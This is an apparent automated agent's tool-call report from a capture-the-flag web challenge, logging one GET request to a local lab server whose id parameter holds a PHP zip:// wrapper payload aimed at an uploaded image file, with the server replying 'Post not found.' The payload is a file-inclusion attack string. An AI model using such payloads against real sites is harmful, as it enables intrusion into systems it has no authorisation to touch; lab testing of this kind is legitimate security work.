# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3ELjmjN4cxwETb9wFlkBfgnz7dG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: flag{
method: GET
query-params: id=zip:///var/www/html/static/images/EternalBlue.webp%23EternalBlue.webp
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/post.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/post.php)
[info] request packet (271 bytes):
GET /post.php?id=zip%3A%2F%2F%2Fvar%2Fwww%2Fhtml%2Fstatic%2Fimages%2FEternalBlue.webp%2523EternalBlue.webp HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 229ns, connect: 191.557µs, server: 1.890817ms, total: 2.377932ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:271] saved to /home/djx/yakit-projects/temp/http-request-1250144566.txt
[info] response packet [size:196] saved to /home/djx/yakit-projects/temp/http-response-3338548420.txt
[info] response packet (196 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 10:41:45 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
[info] searching keyword pattern: flag{
``````````

## STDERR

(empty)
